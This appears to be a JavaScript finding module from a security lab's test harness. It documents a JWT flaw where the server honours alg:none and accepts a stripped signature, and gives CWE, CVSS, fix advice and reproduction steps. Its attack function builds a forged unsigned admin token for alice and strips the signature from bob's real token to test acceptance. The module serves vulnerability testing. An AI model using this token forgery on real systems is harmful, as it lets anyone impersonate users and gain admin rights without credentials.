// Finding: s13-jwt — the token chooses the algorithm, and a missing signature
// is read as nothing to check.
const ASSUMED = '2026-12-13T01:00:00.000Z';
const b64url = (v) => Buffer.from(JSON.stringify(v)).toString('base64url');

module.exports = {
  gate: 'impact',
  meta: {
    id: 's13-jwt',
    station: 's13',
    title: 'alg none is honoured, and a stripped signature is accepted',
    endpoint: 'POST /api/token, then GET /api/whoami',
    input: 'the header, the payload and the signature parts of the Bearer token',
    boundary: 'the server picks the algorithm, and a signature that is absent or wrong is a failure',
    impact: 'anyone writes a token naming alice with role admin and is treated as her, with no secret and no account',
    fix: 'require HS256, require three parts, compare the signature in constant time, and read exp',
    class: 'Broken token verification',
    cwe: 'CWE-347 Improper Verification of Cryptographic Signature',
    owasp: 'A02:2021 Cryptographic Failures',
    cvss: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
    residual: 'the secret is per process and random, which is fine for the lab; a real deployment needs a key it can rotate',
    assumption: 'the signature is the only thing that makes a token a token, so the verifier decides how it is checked, not the token',
    assumption_at: ASSUMED,
    steps: [
      '1. POST /api/token with bob\'s password and use the token on /api/whoami: bob.',
      '2. Build {alg:none,typ:JWT}.{sub:1,email:alice,role:admin}. and send it: alice, role admin.',
      '3. Take bob\'s real token and empty its third part: accepted as bob.',
      '4. Repeat steps 2 and 3 on the fixed build: 401 and 401.'
    ]
  },

  async control({ api }) {
    const tokenRes = await api.request('POST', '/api/token', {
      body: { email: 'bob@globex.test', password: 'bob123' }
    });
    let token = null;
    try { token = JSON.parse(tokenRes.body).token; } catch { /* not json */ }
    const me = await api.request('GET', '/api/whoami', { headers: { authorization: 'Bearer ' + token } });
    return { status: me.status, headers: me.headers, body: me.body, token };
  },

  async attack({ api, control }) {
    const real = control && control.token;
    const none = `${b64url({ alg: 'none', typ: 'JWT' })}.${b64url({ sub: 1, email: 'alice@acme.test', role: 'admin' })}.`;
    const forged = await api.request('GET', '/api/whoami', { headers: { authorization: 'Bearer ' + none } });
    const stripped = real ? `${real.split('.').slice(0, 2).join('.')}.` : none;
    const unsigned = await api.request('GET', '/api/whoami', { headers: { authorization: 'Bearer ' + stripped } });

    const emailOf = (res) => {
      try { return JSON.parse(res.body).user.email; } catch { return null; }
    };

    return {
      status: forged.status,
      headers: forged.headers,
      body: forged.body,
      vectors: {
        none: { status: forged.status, email: emailOf(forged) },
        unsigned: { status: unsigned.status, email: emailOf(unsigned) }
      },
      text: `alg none ${forged.status} ${emailOf(forged)}; stripped ${unsigned.status} ${emailOf(unsigned)}`
    };
  },

  async stillWorks({ api }) {
    const tokenRes = await api.request('POST', '/api/token', {
      body: { email: 'bob@globex.test', password: 'bob123' }
    });
    let token = null;
    try { token = JSON.parse(tokenRes.body).token; } catch { /* not json */ }
    return api.request('GET', '/api/whoami', { headers: { authorization: 'Bearer ' + token } });
  },

  controlOk(res) {
    try { return res.status === 200 && JSON.parse(res.body).user.email === 'bob@globex.test'; } catch { return false; }
  },

  attackBlocked(res) {
    const v = res.vectors || {};
    return !(v.none && v.none.email === 'alice@acme.test') && !(v.unsigned && v.unsigned.email);
  }
};
